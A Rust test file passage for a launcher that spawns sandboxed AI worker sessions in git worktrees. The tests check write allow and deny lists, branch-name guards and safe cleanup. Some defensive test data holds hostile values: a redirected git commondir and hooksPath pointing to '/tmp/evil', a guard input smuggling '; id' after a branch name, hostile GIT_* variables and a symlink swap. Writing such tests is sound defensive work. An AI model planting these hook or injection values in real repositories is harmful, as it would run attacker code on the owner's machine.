        let (ok, out) = l.run_env(&["spawn", name, wt.to_str().unwrap(), ".router/briefs/b.md", "opus"], &[("TMPDIR", t.path().to_str().unwrap())]);
        assert!(ok, "{out}");
        let settings: serde_json::Value = serde_json::from_str(&option(&worker_argv(&l.state, name), "--settings")).unwrap();
        let home = pnpm_home_of(&tmp, wt);
        let hs = home.to_str().unwrap();
        assert_eq!(settings["env"]["PNPM_HOME"], hs, "{name}: its session does not get its own home");
        let allow = settings["sandbox"]["filesystem"]["allowWrite"].as_array().unwrap();
        assert!(allow.iter().any(|v| v.as_str() == Some(hs)), "{name}: its own home is not writable: {allow:?}");
        let other = if name == "a" { pnpm_home_of(&tmp, &l.wt2) } else { pnpm_home_of(&tmp, &l.wt) };
        assert!(!allow.iter().any(|v| v.as_str() == Some(other.to_str().unwrap())), "{name}: the other worktree's home is writable: {allow:?}");
        assert!(!allow.iter().any(|v| v.as_str() == Some(tmp.join("keel-worker-pnpm").to_str().unwrap())), "{name}: a shared pnpm root is writable: {allow:?}");
        assert!(home.is_dir(), "{name}: the launcher did not create its home");
        homes.push(home);
    }
    assert_ne!(homes[0], homes[1], "two worktrees share one pnpm home");
}

/// E-WSANDBOX close, review round 1 finding 3: the home is named from the worktree path, so removing
/// the worktree through the launcher reclaims it - and the old shared layout's `modules-<cksum>` with
/// it - instead of leaving a full package tree under the temp folder for every retired worktree.
#[test]
fn removing_a_worktree_reclaims_its_pnpm_home() {
    let l = launcher();
    let t = tempfile::tempdir().unwrap();
    let tmp = std::fs::canonicalize(t.path()).unwrap();
    let (ok, out) = l.run_env(&["worktree", "add", "wu/E-X/w1"], &[("TMPDIR", t.path().to_str().unwrap())]);
    assert!(ok, "{out}");
    let wt = PathBuf::from(field(&out, "path="));
    let home = pnpm_home_of(&tmp, &wt);
    let cksum = home.file_name().unwrap().to_str().unwrap().rsplit_once('-').unwrap().1.to_string();
    let legacy = tmp.join("keel-worker-pnpm").join(format!("modules-{cksum}"));
    let keep = pnpm_home_of(&tmp, &l.wt2);
    for h in [&home, &legacy, &keep] {
        std::fs::create_dir_all(h.join("store")).unwrap();
        std::fs::write(h.join("store/x"), "x").unwrap();
    }
    let (ok, out) = l.run_env(&["worktree", "remove", "wu/E-X/w1"], &[("TMPDIR", t.path().to_str().unwrap())]);
    assert!(ok, "{out}");
    assert!(!home.exists(), "the removed worktree's pnpm home is still there: {home:?}");
    assert!(!legacy.exists(), "the old shared layout's modules dir is still there: {legacy:?}");
    assert!(keep.is_dir(), "another worktree's pnpm home was removed: {keep:?}");
}

/// E-WSANDBOX close, review round 1 finding 2: no absolute modules dir in the session env - it is what
/// redirected a granted package command run outside `app/` into the app's tree, printing success with no
/// node_modules in the target - and the launcher clears the old link so pnpm writes a real node_modules
/// of its own, which Node and Vite resolve through.
#[test]
fn launcher_sets_no_modules_dir_and_clears_the_old_node_modules_link() {
    let l = launcher();
    let t = tempfile::tempdir().unwrap();
    let tmp = std::fs::canonicalize(t.path()).unwrap();
    let app = l.wt.join("app");
    std::fs::create_dir_all(&app).unwrap();
    std::os::unix::fs::symlink(tmp.join("old-tree"), app.join("node_modules")).unwrap();
    let (ok, out) = l.run_env(&["spawn", "a", l.wt.to_str().unwrap(), ".router/briefs/b.md", "opus"], &[("TMPDIR", t.path().to_str().unwrap())]);
    assert!(ok, "{out}");
    let settings: serde_json::Value = serde_json::from_str(&option(&worker_argv(&l.state, "a"), "--settings")).unwrap();
    assert_eq!(settings["env"].get("pnpm_config_modules_dir"), None, "a global modules dir is still set: {settings}");
    let link = std::fs::symlink_metadata(app.join("node_modules")).map(|m| m.file_type().is_symlink()).unwrap_or(false);
    assert!(!link, "the old app/node_modules link is still there, so pnpm cannot install through it");
}

/// Backlog R33 (DEC-37): a commondir file in the main git dir would send
/// every git the launcher runs to another repository's config. Workers are denied writing it; one
/// found there stops every mode before any git runs or any session starts.
#[test]
fn a_commondir_file_in_the_main_git_dir_stops_the_launcher() {
    let l = launcher();
    let elsewhere = l.main.parent().unwrap().join("elsewhere");
    std::fs::create_dir_all(&elsewhere).unwrap();
    let wt = l.wt.to_str().unwrap();
    // E-WSANDBOX.W7 review round 1: prune too, before its git worktree prune
    let modes = [
        vec!["spawn", "a", wt, ".router/briefs/b.md", "opus"],
        vec!["stop", "a"],
        vec!["worktree", "add", "epic/E"],
        vec!["watchdog", "start", "r"],
        vec!["prune"],
    ];
    // R33: config.worktree too (a url.insteadOf or core.askPass there runs code)
    for f in ["commondir", "config.worktree"] {
        let p = l.main.join(".git").join(f);
        std::fs::write(&p, format!("{}\n", elsewhere.display())).unwrap();
        for args in &modes {
            let (ok, out) = l.run(args);
            assert!(!ok && out.contains(&format!(".git/{f} exists: a main git dir has none")), "{f} {args:?}: {out}");
        }
        // the watchdog's facts never fail: they report it
        let (ok, out) = l.run(&["watchdog", "facts", "r1"]);
        assert!(ok && out.starts_with("Report to r1.\n") && out.contains(&format!(".git/{f} exists")), "{f} facts: {out}");
        std::fs::remove_file(&p).unwrap();
    }
    assert!(calls(&l.state).is_empty(), "{:?}", calls(&l.state));
}

/// R33, its second finding (reproduced by a security review: the owner's `git commit` in a
/// later worktree ran a worker's pre-commit): a worker spawned earlier could write the admin dir of a
/// worktree made later, which its spawn-time deny list does not name. Every launcher run checks every
/// admin dir as linked_ok does, so a commondir that is not ../.., a config.worktree or a gitdir naming
/// no .git stops every mode before any session starts; an admin dir named as git names one after a
/// checkout holding a quote is still denied to the worker, by name.
#[test]
fn every_worktree_admin_dir_is_checked_on_every_run() {
    let l = launcher();
    let later = l.main.parent().unwrap().join("later");
    git(&l.main, &["worktree", "add", "-q", later.to_str().unwrap(), "-b", "later"]);
    let admin = l.main.join(".git/worktrees/later");
    let wt = l.wt.to_str().unwrap();
    // E-WSANDBOX.W7 review round 1: prune too, before its git worktree prune
    let modes = [
        vec!["spawn", "a", wt, ".router/briefs/b.md", "opus"],
        vec!["stop", "a"],
        vec!["worktree", "add", "epic/E"],
        vec!["watchdog", "start", "r"],
        vec!["prune"],
    ];
    let unlinked = "worktree admin dir";
    for (what, file, body) in [
        ("commondir", "commondir", "/tmp/evil.git\n".to_string()),
        ("config.worktree", "config.worktree", "[core]\n\thooksPath = /tmp/evil\n".to_string()),
        ("gitdir", "gitdir", "/tmp/elsewhere\n".to_string()),
    ] {
        let p = admin.join(file);
        let before = std::fs::read_to_string(&p).ok();
        std::fs::write(&p, body).unwrap();
        for args in &modes {
            let (ok, out) = l.run(args);
            assert!(!ok && out.contains(unlinked) && out.contains("does not link to this repository as git made it"), "{what} {args:?}: {out}");
        }
        match before {
            Some(b) => std::fs::write(&p, b).unwrap(),
            None => std::fs::remove_file(&p).unwrap(),
        }
    }
    assert!(calls(&l.state).is_empty(), "{:?}", calls(&l.state));
    // restored, the launcher runs; an admin dir whose name holds a quote and a space (git names it
    // after the checkout) is denied by name too (never skipped)
    let odd = l.main.parent().unwrap().join("o'd d");
    git(&l.main, &["worktree", "add", "-q", odd.to_str().unwrap(), "-b", "odd"]);
    let (ok, out) = l.run(&["spawn", "a", wt, ".router/briefs/b.md", "opus"]);
    assert!(ok, "restored, the launcher runs: {out}");
    let settings: serde_json::Value = serde_json::from_str(&option(&worker_argv(&l.state, "a"), "--settings")).unwrap();
    let deny = settings["sandbox"]["filesystem"]["denyWrite"].to_string();
    assert!(deny.contains("worktrees/o'd-d/commondir") && deny.contains("worktrees/later/config.worktree"), "{deny}");
    l.stop("a");
}

/// E-ROUTER3.W8 (DEC-46, point 4): the review runs in a fresh `--review` worker, the only one granted
/// the cr note; it gets no edit tool, no `git add` and no `git commit`. Every other worker is denied
/// the cr note.
#[test]
fn only_a_review_worker_is_granted_the_cr_note_and_it_gets_no_edit_tools() {
    let l = launcher();
    let wt = l.wt.to_str().unwrap();
    let brief = ".router/briefs/b.md";
    for (i, extra) in
        [vec!["--review", "--review"], vec!["--review", "yes"], vec!["--review=yes"], vec!["--review", "--effort", "high", "--review"]].into_iter().enumerate()
    {
        let name = format!("r{i}");
        let mut args = vec!["spawn", name.as_str(), wt, brief, "opus"];
        args.extend(&extra);
        let (ok, out) = l.run(&args);
        assert!(!ok && out.contains("[--review]"), "{extra:?}: {out}");
        assert_eq!(l.starts(&name), 0, "{extra:?} started a worker");
    }
    let (ok, out) = l.run(&["spawn", "author", wt, brief, "opus"]);
    assert!(ok, "{out}");
    let (ok, out) = l.run(&["spawn", "reviewer", wt, brief, "opus", "--review", "--effort", "high"]);
    assert!(ok, "{out}");
    argv_of(&l.state, "author", false);
    assert_eq!(option(&argv_of(&l.state, "reviewer", true), "--effort"), "high");
    let review = |name: &str| std::fs::read_to_string(run_dir(&l, name).join("review")).unwrap();
    assert_eq!((review("author"), review("reviewer")), ("no\n".to_string(), "yes\n".to_string()));
}

/// E-ROUTER3.W8 (DEC-46, point 12; probe P1: a `--bg` session takes the launching shell's
/// environment, and a leaked GIT_DIR silenced the doc hooks). Run with GIT_* naming another
/// repository, every mode acts on its own repository, that one stays byte-identical, and the CLI the
/// launcher runs sees no GIT_* at all.
#[test]
fn launcher_ignores_inherited_git_variables() {
    let l = launcher();
    let other = l.main.parent().unwrap().join("other");
    decoy(&other);
    let before = decoy_state(&other);
    let hostile = hostile_git_env(&other);
    let env: Vec<(&str, &str)> = hostile.iter().map(|(k, v)| (*k, v.as_str())).collect();
    let run = |args: &[&str]| {
        let (ok, out) = l.run_env(args, &env);
        assert!(ok, "{args:?}: {out}");
        out
    };
    let wt = l.wt.to_str().unwrap();
    let out = run(&["spawn", "n", wt, ".router/briefs/b.md", "opus"]);
    assert!(out.contains(" branch=w ") && out.contains(&format!(" worktree={wt}")), "{out}");
    let mut rows = l.sessions();
    rows.push(router_row(&l));
    l.set_sessions(&rows);
    let out = run(&["watchdog", "facts", "r1"]);
    assert!(out.contains("n: DONE · quiet ? · w · "), "{out}");
    assert!(run(&["stop", "n"]).starts_with("STOPPED name=n "));
    let p = format!("{}-E-X-w1-a", l.main.display());
    assert!(run(&["worktree", "add", "wu/E-X/w1-a"]).starts_with(&format!("WORKTREE path={p} branch=wu/E-X/w1-a base=epic/E-X ")));
    assert_eq!(run(&["worktree", "remove", "wu/E-X/w1-a"]), format!("REMOVED path={p} branch=wu/E-X/w1-a\n"));
    assert_eq!(decoy_state(&other), before, "the other repository changed");
    let seen = std::fs::read_to_string(l.state.join("git-env")).unwrap_or_default();
    assert!(seen.is_empty(), "the CLI saw {seen}");
    assert!(calls(&l.state).iter().any(|(_, a)| a[0] == "--bg"), "no session started");
}

/// E-ROUTER3.W8 (W3 absorbed, backlog R1): a worktree whose branch predates the worker persona would
/// start a session without `--agent worker`'s file, which this repository's settings make a router.
/// Refused before any run dir or brief copy exists; so is a detached worktree (DEC-46 point 15).
#[test]
fn spawn_refuses_a_worktree_without_the_worker_persona() {
    let l = launcher();
    std::fs::remove_file(l.wt.join(".claude/agents/worker.md")).unwrap();
    let (ok, out) = l.run(&["spawn", "n", l.wt.to_str().unwrap(), ".router/briefs/b.md", "opus"]);
    assert!(!ok, "{out}");
    assert!(out.contains(&format!("no worker persona in {} (.claude/agents/worker.md): merge the base branch that carries it", l.wt.display())), "{out}");
    git(&l.wt2, &["checkout", "-q", "--detach"]);
    let (ok, out) = l.run(&["spawn", "n", l.wt2.to_str().unwrap(), ".router/briefs/b.md", "opus"]);
    assert!(!ok && out.contains("has a detached HEAD: a worker runs on a branch"), "{out}");
    assert_eq!(l.starts("n"), 0);
    assert!(!l.main.join(".router/runs").exists(), "a refused spawn left a run dir");
    assert!(brief_copies(&l.wt).is_empty() && brief_copies(&l.wt2).is_empty());
}

/// E-ROUTER3.W8 (W3 absorbed, backlog R6 row 3): two launches of one name in the same second both
/// passed the live check. The lock covers the live check and the start; no lock outlives a launch,
/// whatever its outcome, and another name is not held up.
#[test]
fn a_name_whose_launch_is_in_progress_is_refused_and_no_lock_outlives_a_launch() {
    let l = launcher();
    let (wt, wt2, brief) = (l.wt.to_str().unwrap(), l.wt2.to_str().unwrap(), ".router/briefs/b.md");
    let runs = l.main.join(".router/runs");
    let lock = runs.join(".lock-n");
    std::fs::create_dir_all(&lock).unwrap();
    let (ok, out) = l.run(&["spawn", "n", wt, brief, "opus"]);
    assert!(!ok && out.contains(&format!("a launch of n is in progress ({})", lock.display())), "{out}");
    assert_eq!(l.starts("n"), 0);
    assert!(lock.exists(), "a refused launch removed the lock it did not take");
    let locks = || std::fs::read_dir(&runs).unwrap().filter(|e| e.as_ref().unwrap().file_name().to_str().unwrap().starts_with(".lock-")).count();
    // RUNNING, while n's launch holds its lock
    let (ok, out) = l.run(&["spawn", "m", wt, brief, "opus"]);
    assert!(ok && out.starts_with("RUNNING name=m "), "{out}");
    std::fs::remove_dir(&lock).unwrap();
    assert_eq!(locks(), 0, "RUNNING");
    // refused inside the lock: the name is live
    let (ok, out) = l.run(&["spawn", "m", wt2, brief, "opus"]);
    assert!(!ok && out.contains("still running"), "{out}");
    assert_eq!(locks(), 0, "refused");
    // DEAD
    std::fs::write(l.state.join("refuse"), "no\n").unwrap();
    let (ok, out) = l.run(&["spawn", "d", wt, brief, "opus"]);
    assert!(!ok && out.starts_with("DEAD name=d "), "{out}");
    assert_eq!(locks(), 0, "DEAD");
    std::fs::remove_file(l.state.join("refuse")).unwrap();
    // UNLISTED: the live check reads the list, the look after the start cannot
    std::fs::write(l.state.join("agents-ok"), "1").unwrap();
    let (ok, out) = l.run(&["spawn", "u", wt, brief, "opus"]);
    assert!(!ok && out.starts_with("UNLISTED name=u "), "{out}");
    assert_eq!(locks(), 0, "UNLISTED");
}

/// E-ROUTER3.W8 (W3 absorbed, backlog R6 row 2; DEC-46 point 15): stop removes the brief copies its
/// session's run dir records, only a real `.router-brief.XXXXXX` dir directly under that worktree, and
/// leaves another session's; `drift=` names the branch the worktree moved to since the spawn.
#[test]
fn stop_removes_that_sessions_brief_copies_and_reports_branch_drift() {
    let l = launcher();
    let (wt, wt2, brief) = (l.wt.to_str().unwrap(), l.wt2.to_str().unwrap(), ".router/briefs/b.md");
    let copy = |name: &str, wt: &str| {
        let (ok, out) = l.run(&["spawn", name, wt, brief, "opus"]);
        assert!(ok, "{out}");
        PathBuf::from(field(&out, "brief=")).parent().unwrap().to_path_buf()
    };
    let (a, b) = (copy("a", wt), copy("b", wt));
    let (ok, out) = l.run(&["stop", "a"]);
    assert!(ok && !out.contains("drift="), "{out}");
    assert!(!a.exists() && b.join("brief.md").exists(), "a's copy {a:?}, b's copy {b:?}");

    git(&l.wt, &["switch", "-q", "-c", "other"]);
    let (ok, out) = l.run(&["stop", "b"]);
    assert!(ok && out.ends_with(" drift=other\n"), "{out}");
    assert!(!b.exists());
    assert!(brief_copies(&l.wt).is_empty(), "{:?}", brief_copies(&l.wt));

    // a recorded copy swapped for a symlink is not followed
    let victim = l.main.parent().unwrap().join("victim");
    std::fs::create_dir_all(&victim).unwrap();
    std::fs::write(victim.join("keep"), "x").unwrap();
    let c = copy("c", wt2);
    std::fs::remove_dir_all(&c).unwrap();
    std::os::unix::fs::symlink(&victim, &c).unwrap();
    l.stop("c");
    assert!(victim.join("keep").exists(), "stop followed a symlinked copy");
    // a recorded path outside the worktree is not removed
    let outside = l.main.parent().unwrap().join(".router-brief.ABCDEF");
    std::fs::create_dir_all(&outside).unwrap();
    copy("e", wt2);
    let rd = run_dir(&l, "e");
    let set_mode = |p: &Path, m: u32| std::fs::set_permissions(p, std::os::unix::fs::PermissionsExt::from_mode(m)).unwrap();
    set_mode(&rd, 0o755);
    set_mode(&rd.join("brief-copy"), 0o644);
    std::fs::write(rd.join("brief-copy"), format!("{}\n", outside.display())).unwrap();
    l.stop("e");
    assert!(outside.exists(), "stop removed a path outside the worktree");
}

/// E-ROUTER3.W8 (DEC-46, points 2 and 3): the router creates a worktree for an epic or WU branch
/// only, off its fixed base (main, or the WU's epic), at the path derived from the branch; an
/// existing branch is checked out as it is. A refusal creates nothing.
#[test]
fn worktree_add_cuts_an_epic_or_wu_branch_off_its_base_at_the_derived_path() {
    let l = launcher();
    let m = l.main.to_str().unwrap();
    let tip = |r: &str| String::from_utf8(git(&l.main, &["rev-parse", r]).stdout).unwrap().trim().to_string();
    git(&l.main, &["commit", "-q", "--allow-empty", "-m", "main moves on"]);
    git(&l.main, &["branch", "wu/E-X/w2-b", "main"]);
    for (b, path, base, at) in [
        ("wu/E-X/w1-a", format!("{m}-E-X-w1-a"), "epic/E-X", tip("epic/E-X")),
        ("epic/E-Y", format!("{m}-E-Y"), "main", tip("main")),
        ("wu/E-X/w2-b", format!("{m}-E-X-w2-b"), "epic/E-X", tip("main")),
    ] {
        let (ok, out) = l.run(&["worktree", "add", b]);
        assert!(ok, "{out}");
        assert_eq!(out.lines().last().unwrap(), format!("WORKTREE path={path} branch={b} base={base} tip={at}"));
        assert_eq!(String::from_utf8(git(Path::new(&path), &["branch", "--show-current"]).stdout).unwrap().trim(), b);
        assert_eq!(tip(b), at, "{b}");
    }
    assert_ne!(tip("epic/E-X"), tip("main"));
    // E-GHREVERT.W1, keep 4: a task is cut off its WU branch; with no WU branch it is refused
    git(&l.main, &["commit", "-q", "--allow-empty", "-m", "the WU moves on", "--no-verify"]);
    git(&l.main, &["branch", "-f", "wu/E-X/w5-e", "HEAD"]);
    let (ok, out) = l.run(&["worktree", "add", "wu/E-X/w5-e_skill-line"]);
    assert!(ok, "{out}");
    assert_eq!(
        out.lines().last().unwrap(),
        format!("WORKTREE path={m}-E-X-w5-e_skill-line branch=wu/E-X/w5-e_skill-line base=wu/E-X/w5-e tip={}", tip("wu/E-X/w5-e"))
    );
    let (ok, out) = l.run(&["worktree", "add", "wu/E-X/w6-f_t"]);
    assert!(!ok && out.contains("base branch wu/E-X/w6-f does not exist"), "{out}");
    let (ok, out) = l.run(&["spawn", "n", &format!("{m}-E-X-w1-a"), ".router/briefs/b.md", "opus"]);
    assert!(ok && out.contains(" branch=wu/E-X/w1-a "), "{out}");

    git(&l.main, &["worktree", "add", "-q", "../elsewhere", "-b", "wu/E-X/w3-c"]);
    std::fs::create_dir_all(format!("{m}-E-X-w4-d")).unwrap();
    let shape = "branch must be epic/<E> or wu/<E>/<slug> in plain words";
    let snapshot = || {
        let mut d: Vec<String> = std::fs::read_dir(l.main.parent().unwrap()).unwrap().map(|e| e.unwrap().file_name().into_string().unwrap()).collect();
        d.sort();
        (d, git(&l.main, &["worktree", "list", "--porcelain"]).stdout, git(&l.main, &["for-each-ref"]).stdout)
    };
    let before = snapshot();
    for (args, why) in [
        (vec!["feature/x"], shape.to_string()),
        (vec!["main"], shape.into()),
        (vec!["wu/E-X"], shape.into()),
        (vec!["wu/E-X/a/b"], shape.into()),
        (vec!["epic/E..X"], shape.into()),
        (vec!["epic/-x"], shape.into()),
        (vec!["epic/E X"], shape.into()),
        (vec!["epic/E-X\nwu/E-X/w9"], shape.into()),
        (vec!["epic/"], shape.into()),
        (vec!["epic/E-X.lock"], "not a valid branch name: epic/E-X.lock".into()),
        (vec!["wu/E-Z/w1"], "base branch epic/E-Z does not exist".into()),
        (vec!["wu/E-X/w3-c"], format!("branch wu/E-X/w3-c is checked out at {}", l.main.parent().unwrap().join("elsewhere").display())),
        (vec!["wu/E-X/w4-d"], format!("path {m}-E-X-w4-d exists")),
        (vec![], "worktree add|remove <branch>".into()),
        (vec!["epic/E-Q", "x"], "worktree add|remove <branch>".into()),
    ] {
        let mut a = vec!["worktree", "add"];
        a.extend(&args);
        let (ok, out) = l.run(&a);
        assert!(!ok && out.contains(&why), "{args:?} not refused for {why}: {out}");
    }
    let (ok, out) = l.run(&["worktree", "move", "epic/E-Q"]);
    assert!(!ok && out.contains("worktree add|remove <branch>"), "{out}");
    assert!(before == snapshot(), "a refused worktree add changed the repository or its parent dir");
}

/// E-ROUTER3.W8 (DEC-46, point 5): the router removes a clean worktree whose branch is merged into its
/// base and in which no session runs, never its own checkout or the main one; the branch stays.
/// E-WTCLEAN: its ignored files, docs/.archive/ included, go with it.
#[test]
fn worktree_remove_takes_only_a_clean_merged_worktree_with_no_session_in_it() {
    let l = launcher();
    let b = "wu/E-X/w1-a";
    let (ok, out) = l.run(&["worktree", "add", b]);
    assert!(ok, "{out}");
    let p = PathBuf::from(field(&out, "path="));
    let refused = |why: &str| {
        let (ok, out) = l.run(&["worktree", "remove", b]);
        assert!(!ok && out.contains(why), "not refused for {why}: {out}");
        assert!(p.join(".git").exists(), "{why}: the worktree is gone");
    };
    let (ok, out) = l.run(&["spawn", "n", p.to_str().unwrap(), ".router/briefs/b.md", "opus"]);
    assert!(ok, "{out}");
    refused(&format!("worktree remove {b} refused: a session runs in {}; override after the checks below, or ask the owner", p.display()));
    l.stop("n");
    std::fs::write(l.state.join("agents-ok"), "0").unwrap();
    refused("cannot list sessions (claude agents --json)");
    std::fs::remove_file(l.state.join("agents-ok")).unwrap();
    std::fs::write(p.join("new.txt"), "x").unwrap();
    refused("refused: uncommitted changes; override after");
    std::fs::remove_file(p.join("new.txt")).unwrap();
    git(&p, &["commit", "-q", "--allow-empty", "-m", "wu work"]);
    refused("refused: branch not merged into epic/E-X; override after");
    git(&l.main, &["branch", "-f", "epic/E-X", b]);
    let (ok, out) = l.run(&["worktree", "remove", "epic/E-X"]);
    assert!(!ok && out.contains("branch epic/E-X is checked out in no worktree"), "{out}");

    // the launcher's own checkout and the main one, with a router in a linked worktree
    git(&l.main, &["switch", "-q", "-c", "epic/E-M"]);
    git(&l.wt2, &["switch", "-q", "-c", "epic/E-R"]);
    for (branch, why) in [("epic/E-R", "may not remove the router's own checkout"), ("epic/E-M", "may not remove the repository's main checkout")] {
        let o = l.cmd(&["worktree", "remove", branch], &[]).current_dir(&l.wt2).output().unwrap();
        assert!(!o.status.success() && String::from_utf8_lossy(&o.stderr).contains(why), "{branch}: {o:?}");
    }

    // E-WTCLEAN (owner, 2026-11-29; turns 172a4ca1 around): an ignored archive of distilled docs goes
    // with the worktree
    let exclude = l.main.join(".git/info/exclude");
    let mut ex = std::fs::read_to_string(&exclude).unwrap_or_default();
    ex.push_str("\ndocs/.archive/\n");
    std::fs::write(&exclude, ex).unwrap();
    std::fs::create_dir_all(p.join("docs/.archive")).unwrap();
    std::fs::write(p.join("docs/.archive/plan.html"), "x").unwrap();

    // an ignored build dir does not block either
    std::fs::create_dir_all(p.join("target/debug")).unwrap();
    std::fs::write(p.join("target/debug/x"), "x").unwrap();
    let (ok, out) = l.run(&["worktree", "remove", b]);
    assert_eq!((ok, out.as_str()), (true, format!("REMOVED path={} branch={b}\n", p.display()).as_str()));
    assert!(!p.exists(), "the worktree or its archive is still there");
    assert!(!String::from_utf8(git(&l.main, &["worktree", "list"]).stdout).unwrap().contains(p.to_str().unwrap()));
    git(&l.main, &["rev-parse", "--verify", "-q", b]);
}

#[test]
fn router_guard_admits_the_two_worktree_shapes_in_plain_words_only() {
    for ok in [
        "scripts/router-worker.sh worktree add epic/E-X",
        "scripts/router-worker.sh worktree add wu/E-X/w1-a",
        "scripts/router-worker.sh worktree remove epic/E-X",
        "scripts/router-worker.sh worktree remove wu/E-X/w1-a",
        // E-GHREVERT.W1, keep 4: a task, which the guard admits as it did on 15 November
        "scripts/router-worker.sh worktree add wu/E-X/w1-a_skill-line",
        "scripts/router-worker.sh worktree remove wu/E-X/w1-a_skill-line",
    ] {
        assert_eq!(bash(ok), None, "guard denied {ok:?}");
    }
    for no in [
        "scripts/router-worker.sh worktree add",
        "scripts/router-worker.sh worktree remove",
        "scripts/router-worker.sh worktree add epic/E-X wu/E-X/w1-a",
        "scripts/router-worker.sh worktree add feature/x",
        "scripts/router-worker.sh worktree add main",
        "scripts/router-worker.sh worktree add wu/../x",
        "scripts/router-worker.sh worktree add epic/E..X",
        "scripts/router-worker.sh worktree add -b epic/E-X",
        "scripts/router-worker.sh worktree add \"epic/E-X\"",
        "scripts/router-worker.sh worktree add epic/$USER",
        "scripts/router-worker.sh worktree add epic/E-X; id",
        "scripts/router-worker.sh worktree prune",
        "scripts/router-worker.sh worktree list",
        "scripts/router-worker.sh worktree move epic/E-X",
        "scripts/router-worker.sh worktreex add epic/E-X",
    ] {
        assert!(bash(no).is_some(), "guard allowed {no:?}");
    }
    assert!(bash("scripts/router-worker.sh worktree prune").unwrap().contains("worktree add|remove <epic/E or wu/E/slug>"));
}

/// E-ROUTER3.W8 (DEC-46, point 2): the launcher's branch words are the committed branch policy, and
/// whatever name it accepts derives a path beside the main checkout, never into or above another dir.
#[test]
fn worktree_branches_follow_the_committed_branch_policy() {
    let sh = std::fs::read_to_string(root().join("scripts/router-worker.sh")).unwrap();
    let line = sh.lines().find(|l| l.starts_with("main_b=")).unwrap();
    let launcher_words: Vec<&str> = line.split(' ').map(|w| w.split_once('=').unwrap().1).collect();
    let config = std::fs::read_to_string(root().join(".keel/config.toml")).unwrap();
    let value = |k: &str| {
        config
            .lines()
            .skip_while(|l| !l.starts_with("[branches]"))
            .find_map(|l| l.strip_prefix(&format!("{k} = \"")))
            .map(|v| v.split('"').next().unwrap())
            .unwrap()
    };
    assert_eq!(launcher_words, [value("main"), value("epic_prefix"), value("wu_prefix")]);

    let l = launcher();
    let parent = l.main.parent().unwrap();
    let mut rng = Rng(0x5eed_0008);
    let mut accepted = 0;
    for _ in 0..40 {
        let head = ["epic/", "wu/E-X/", "wu/", "Epic/", "", "-"][rng.next() as usize % 6];
        let body: String = (0..1 + rng.next() % 6).map(|_| ["a", "Z", "0", ".", "-", "_", "/"][rng.next() as usize % 7]).collect();
        let name = format!("{head}{body}");
        let (ok, out) = l.run(&["worktree", "add", &name]);
        if name.contains("..") || name.matches('/').count() > 2 {
            assert!(!ok, "{name:?} accepted: {out}");
        }
        if ok {
            accepted += 1;
            let path = PathBuf::from(field(&out, "path="));
            assert_eq!(path.parent(), Some(parent), "{name:?}: {out}");
            assert!(path.file_name().unwrap().to_str().unwrap().starts_with("main-"), "{name:?}: {out}");
        }
    }
    assert!(accepted > 0, "no generated name was accepted");
}

/// E-ROUTER3.W5: the router's rule-bearing text says what the launcher at this tip prints and holds no
/// retired mechanism. Every outcome word the launcher prints as `<WORD> name=` or `<WORD> path=` is in
/// worker-ops, with the UNLISTED respawn instruction, the stop refusal by state and the deny list as
/// intent; no current text names `wait`, `.router/out`, a router that never messages or (E-WSANDBOX.W5)
/// a worker that is never revived
/// (lessons.md is the dated record of what was, so it is not read); router.md's body names the two
/// fleet tools; project-router states the committed sign-off tiers.
#[test]
fn router_text_names_what_the_launcher_prints_and_no_retired_mechanism() {
    let read = |p: &str| std::fs::read_to_string(root().join(p)).unwrap();
    let launcher = read("scripts/router-worker.sh");
    let ops = read("skills/keel-router/references/worker-ops.md");
    let words: std::collections::BTreeSet<String> =
        regex::Regex::new(r#"echo "([A-Z]+) (?:name|path)="#).unwrap().captures_iter(&launcher).map(|c| c[1].to_string()).collect();
    assert!(words.len() >= 6, "the launcher's outcome words were not found: {words:?}");
    for w in &words {
        assert!(ops.contains(&format!("{w} name=")) || ops.contains(&format!("{w} path=")), "worker-ops never names {w}");
    }
    for (said, why) in [
        ("before any respawn", "UNLISTED's instruction to check ListAgents"),
        ("override after the checks below, or ask the", "stop's refusal of a worker still busy (E-WTCLEAN)"),
        ("state=<state>", "stop of a dead worker, naming its state (E-WSANDBOX.W7 C9)"),
        ("PRUNED worktrees=", "prune's outcome line (E-WSANDBOX.W7 C10)"),
        ("intent", "the deny list as intent, the sandbox as the bound"),
    ] {
        assert!(ops.contains(said), "worker-ops omits {why}");
    }
    assert!(launcher.contains("check ListAgents before any respawn") && launcher.contains("override after the checks below, or ask the owner"));
    assert!(launcher.contains("state=${status:-unknown}"), "stop no longer names a dead worker's state");

    let mut current = Vec::new();
    for dir in ["skills/keel-router", ".claude/skills/keel-router"] {
        for f in [
            "SKILL.md",
            "references/worker-ops.md",
            "references/commands.md",
            "references/messages.md",
            "references/brief-skeleton.md",
            "references/review-checklists.md",
            "references/project-router-template.md",
        ] {
            current.push(format!("{dir}/{f}"));
        }
    }
    current.extend([".claude/skills/project-router/SKILL.md".to_string(), ".claude/agents/router.md".to_string()]);
    for f in &current {
        let body = read(f);
        for retired in ["router-worker.sh wait", "<launcher> wait", ".router/out", "never message", "never revived", "has no resume", "No resume"] {
            assert!(!body.contains(retired), "{f} names the retired {retired:?}");
        }
    }

    let agent = read(".claude/agents/router.md");
    let body = agent.splitn(3, "---\n").nth(2).unwrap();
    for t in ["SendMessage", "ListAgents"] {
        assert!(body.contains(&format!("`{t}`")), "router.md's posture omits {t}");
    }
    // E-APPLIST.W1: the router's three update-log verbs, in the words the guard admits, and never set or
    // alert. E-WSANDBOX.W7 G2 (owner, 2026-11-28): router.md lists no shapes and points to the guard and
    // UC-ROUTE-6, so the words are pinned in UC-ROUTE-6.
    let uc = read("docs/use-cases/router.yaml").split_whitespace().collect::<Vec<_>>().join(" ");
    for shape in [
        "`scripts/router-app.sh start <router-name>`",
        "stage <wu> plan-in-work|plan-to-read|plan-approved|building|in-review [<tip>]",
        "`del question/<id>`",
        "never `set` or `alert`",
    ] {
        assert!(uc.contains(shape), "UC-ROUTE-6 omits the update-log shape {shape:?}");
    }

    let policy: toml::Value = read(".keel/config.toml").parse().unwrap();
    let tiers: Vec<String> = policy["mr"]["tiers"].as_array().unwrap().iter().map(|t| format!("{t}")).collect();
    let tiers = format!("tiers = [{}]", tiers.join(", "));
    assert!(read(".claude/skills/project-router/SKILL.md").contains(&tiers), "project-router does not state {tiers}");
}

// E-WSANDBOX.W7: the abilities and fixes the owner picked on 2026-11-28 (the W7 plan pair, details.candidates
// C1, C5, C6, C9, C10, C11 and details.gaps G1, G2, G4).

/// C1: the router reads more of git in plain words - git grep (at any ref), git ls-tree, git worktree list
/// and git branch --list - and never git grep's pager option, which runs a command.
#[test]
